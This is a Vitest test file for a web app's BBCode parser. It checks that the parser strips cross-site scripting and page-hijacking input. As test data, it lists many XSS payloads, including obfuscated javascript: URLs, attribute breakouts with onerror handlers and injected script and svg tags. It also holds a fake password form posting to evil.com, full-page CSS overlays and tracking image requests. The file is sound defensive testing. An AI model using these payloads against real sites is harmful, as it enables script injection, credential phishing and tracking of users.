import { describe, expect, it, vi } from 'vitest'
import { parseBBCode } from '../bbcode'

vi.mock('@/main', () => ({}))
vi.mock('@/config', () => ({ config: { referrer_allowed_domains: ['allowed.com'] } }))

const render = (bbcode: string) => {
  const container = document.createElement('div')
  container.innerHTML = parseBBCode(bbcode)
  return container
}

const URL_ATTRIBUTES = ['href', 'src', 'action', 'formaction', 'xlink:href', 'srcset', 'poster', 'background']

// a url the browser cannot parse leads nowhere
const isDangerousUrl = (url: string) => URL.canParse(url, 'https://arcadia.test') && !/^https?:$/.test(new URL(url, 'https://arcadia.test').protocol)

// everything in the html able to run code, whatever its exact form
const findDangers = (container: HTMLElement) => [
  ...[...container.querySelectorAll('script, iframe, object, embed, base, meta, link, animate, set, foreignObject')].map((element) => element.outerHTML),
  ...[...container.querySelectorAll('*')].flatMap((element) =>
    [...element.attributes]
      .filter(({ name, value }) => name.startsWith('on') || name === 'srcdoc' || (URL_ATTRIBUTES.includes(name) && isDangerousUrl(value)))
      .map(({ name, value }) => `${element.tagName} ${name}=${value}`),
  ),
]

describe('parseBBCode with malicious content', () => {
  it.each([
    // urls of the bbcode tags
    '[url=javascript:alert(1)]x[/url]',
    '[url]javascript:alert(1)[/url]',
    '[url=JaVaScRiPt:alert(1)]x[/url]',
    '[url="java\tscript:alert(1)"]x[/url]',
    '[url="\u0001javascript:alert(1)"]x[/url]',
    '[url=&#106;avascript:alert(1)]x[/url]',
    '[url=data:text/html,<script>alert(1)</script>]x[/url]',
    '[url][b]javascript:alert(1)[/b][/url]',
    '[img]javascript:alert(1)[/img]',
    '[img]data:text/html,<script>alert(1)</script>[/img]',
    '[a href=javascript:alert(1)]x[/a]',
    // attribute breakouts
    '[url=\'https://a.com" onmouseover="alert(1)\']x[/url]',
    '[url]https://a.com" onmouseover="alert(1)[/url]',
    '[img]x" onerror="alert(1)[/img]',
    "[img]x' onerror='alert(1)[/img]",
    '[img]x"><script>alert(1)</script>[/img]',
    '[img onerror=alert(1)]x[/img]',
    '[img alt="x\\" onerror=\\"alert(1)"]x[/img]',
    '[b onclick=alert(1)]x[/b]',
    '[div onclick=alert(1)]x[/div]',
    '[color=\'red" onclick="alert(1)\']x[/color]',
    '[size="1\\" onclick=\\"alert(1)"]x[/size]',
    // tags the preset does not know are rendered as html tags
    '[script]alert(1)[/script]',
    '[iframe src=https://evil.com][/iframe]',
    '[iframe srcdoc="<script>alert(1)</script>"][/iframe]',
    '[svg onload=alert(1)][/svg]',
    // raw html
    '<script>alert(1)</script>',
    '<ScRiPt src=https://evil.com/x.js></sCrIpT>',
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(1)>',
    '<svg><script>alert(1)</script></svg>',
    '<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>',
    '<svg><a><animate attributeName=href values=javascript:alert(1) /></a></svg>',
    '<a href="javascript:alert(1)">x</a>',
    '<a href="jAvAsCrIpT&colon;alert(1)">x</a>',
    '<a href="&#106;avascript:alert(1)">x</a>',
    '<a href="java&#x09;script:alert(1)">x</a>',
    '<a href="data:text/html,<script>alert(1)</script>">x</a>',
    '<form action="javascript:alert(1)"><button formaction="javascript:alert(1)">x</button></form>',
    '<details open ontoggle=alert(1)>x</details>',
    '<object data="javascript:alert(1)"></object><embed src="javascript:alert(1)">',
    '<base href="https://evil.com"><meta http-equiv="refresh" content="0;url=https://evil.com"><link rel=stylesheet href="https://evil.com">',
    // split over several tags
    '[b]<script>[/b]alert(1)[b]</script>[/b]',
    '<scr[b]ipt>alert(1)</scr[/b]ipt>',
    '<scr<script>ipt>alert(1)</scr</script>ipt>',
    '[url=https://a.com][img]x" onerror="alert(1)[/img][/url]',
    '[code]<img src=x onerror=alert(1)>[/code]',
    '[quote][list][*]<svg/onload=alert(1)>[/list][/quote]',
  ])('renders %j harmless', (bbcode) => {
    // surrounded by text too, as leading elements are parsed differently
    expect(findDangers(render(bbcode))).toEqual([])
    expect(findDangers(render(`before ${bbcode} after`))).toEqual([])
  })

  it('has a check detecting what it looks for', () => {
    const container = document.createElement('div')
    container.innerHTML = '<a href=" java&#9;script:alert(1)" onclick="x">x</a><iframe srcdoc="x"></iframe>'
    expect(findDangers(container)).toHaveLength(4)
  })
})

describe('parseBBCode with content hijacking the page', () => {
  it.each([
    // css applied to the whole page
    ['x<style>body{display:none}</style>', 'x'],
    ['x[style]body{display:none}[/style]', 'x<span>body{display:none}</span>'],
    // forms asking for credentials, and the other controls
    ['[form action=https://evil.com][input type=password name=p][button]Sign in[/button][/form]', 'Sign in'],
    ['<form action="https://evil.com"><label>Password<textarea name="p">a</textarea></label></form>', 'Passworda'],
    ['[select][option]a[/option][/select]', 'a'],
    ['<dialog open>x</dialog>', 'x'],
    // embedded content
    ['x<svg><style>*{display:none}</style></svg><math><mtext>y</mtext></math>', 'x'],
    ['x<video src="https://evil.com/a.mp4" autoplay></video><audio src="https://evil.com/a.mp3" autoplay></audio>', 'x'],
    // elements covering the page, through a style or the classes of the app
    ['[div style="position:fixed;inset:0;z-index:9999"]x[/div]', '<div>x</div>'],
    ['[div style="position:fixed;color:red;width:100vw;margin:-999px"]x[/div]', '<div style="color: red;">x</div>'],
    ['[div class="fixed top-0 left-0 w-screen h-screen z-5"]x[/div]', '<div>x</div>'],
    ['[img class=fixed id=app style="position:fixed"]https://a.com/b.png[/img]', '<img src="https://a.com/b.png">'],
    ['[color=red;position:fixed;inset:0]x[/color]', '<span style="color: red;">x</span>'],
    ['[div style="transform:scale(99);opacity:0;content:x"]x[/div]', '<div>x</div>'],
    // requests to other sites, revealing who reads the page
    ['[div style="background:url(https://evil.com/a.png)"]x[/div]', '<div>x</div>'],
    ['[div style="color:url(https://evil.com/a.png);--a:url(https://evil.com/a.png)"]x[/div]', '<div>x</div>'],
    // names shadowing the globals of the page, or stealing its anchors
    ['[a id=rating-1 name=location]x[/a]', '<a>x</a>'],
    ['<img name="getElementById" id="top-bar" data-pc-name="toast" aria-label="x" src="/a.png">', '<img src="/a.png">'],
  ])('renders %j without what is not formatting', (bbcode, expected) => {
    expect(parseBBCode(bbcode)).toBe(expected)
  })
})

describe('parseBBCode', () => {
  it.each([
    ['[b]x[/b]', '<span style="font-weight: bold;">x</span>'],
    ['[i]x[/i]', '<span style="font-style: italic;">x</span>'],
    ['[u]x[/u]', '<span style="text-decoration: underline;">x</span>'],
    ['[s]x[/s]', '<span style="text-decoration: line-through;">x</span>'],
    ['[b][i]x[/i] y[/b]', '<span style="font-weight: bold;"><span style="font-style: italic;">x</span> y</span>'],
    ['[color=red]x[/color]', '<span style="color: red;">x</span>'],
    ['[color=#FFD700]x[/color]', '<span style="color: rgb(255, 215, 0);">x</span>'],
    ['[color=rgb(1, 2, 3)]x[/color]', '<span style="color: rgb(1, 2, 3);">x</span>'],
    ['[size=20]x[/size]', '<span style="font-size: 2em;">x</span>'],
    ['[style color=red size=20px]x[/style]', '<span style="color: red; font-size: 20px;">x</span>'],
    ['[center]x[/center]', '<center>x</center>'],
    ['[div style="text-align: right"]x[/div]', '<div style="text-align: right;">x</div>'],
    ['[url=https://a.com/?b=1&c=2]x[/url]', '<a href="https://a.com/?b=1&amp;c=2">x</a>'],
    ['[url]https://a.com/b[/url]', '<a href="https://a.com/b">https://a.com/b</a>'],
    ['[url=/torrents]x[/url]', '<a href="/torrents">x</a>'],
    ['[img]https://a.com/b.png[/img]', '<img src="https://a.com/b.png">'],
    ['[img width="100" height="50" alt="a" title="t"]https://a.com/b.png[/img]', '<img width="100" height="50" alt="a" title="t" src="https://a.com/b.png">'],
    ['[quote=someone]x[/quote]', '<blockquote><p>x</p></blockquote>'],
    ['[quote]x[/quote]', '<blockquote><p>x</p></blockquote>'],
    ['[code]x[/code]', '<pre>x</pre>'],
    ['[list][*]a[*]b[/list]', '<ul><li>a</li><li>b</li></ul>'],
    ['[list=1][*]a[/list]', '<ol type="1"><li>a</li></ol>'],
    // the tags without a bbcode equivalent are rendered as the html ones
    ['[table][tr][th]a[/th][td colspan=2]b[/td][/tr][/table]', '<table><tbody><tr><th>a</th><td colspan="2">b</td></tr></tbody></table>'],
    ['[h2]a[/h2]x[sup]2[/sup]', '<h2>a</h2>x<sup>2</sup>'],
    ['a\nb\n\nc', 'a<br>\nb<br>\n<br>\nc'],
    ['[b]a\nb[/b]', '<span style="font-weight: bold;">a<br>\nb</span>'],
    ['1 < 2 & 3 > 2', '1 &lt; 2 &amp; 3 &gt; 2'],
    ['', ''],
  ])('renders %j', (bbcode, expected) => {
    expect(parseBBCode(bbcode)).toBe(expected)
  })

  it.each([
    ['[url=https://allowed.com/a]x[/url]', 'strict-origin'],
    ['[img]https://allowed.com/a.png[/img]', 'strict-origin'],
    ['[url=https://other.com/a]x[/url]', null],
    ['[img]https://other.com/a.png[/img]', null],
    ['[url=https://allowed.com.other.com/a]x[/url]', null],
    // the policy set by the author of the content is ignored
    ['<a href="https://other.com" referrerpolicy="unsafe-url">x</a>', null],
    ['<img src="https://allowed.com/a.png" referrerpolicy="unsafe-url">', 'strict-origin'],
  ])('sets the referrer policy of %j to %s', (bbcode, expected) => {
    expect(render(bbcode).querySelector('a, img')?.getAttribute('referrerpolicy')).toBe(expected)
  })
})
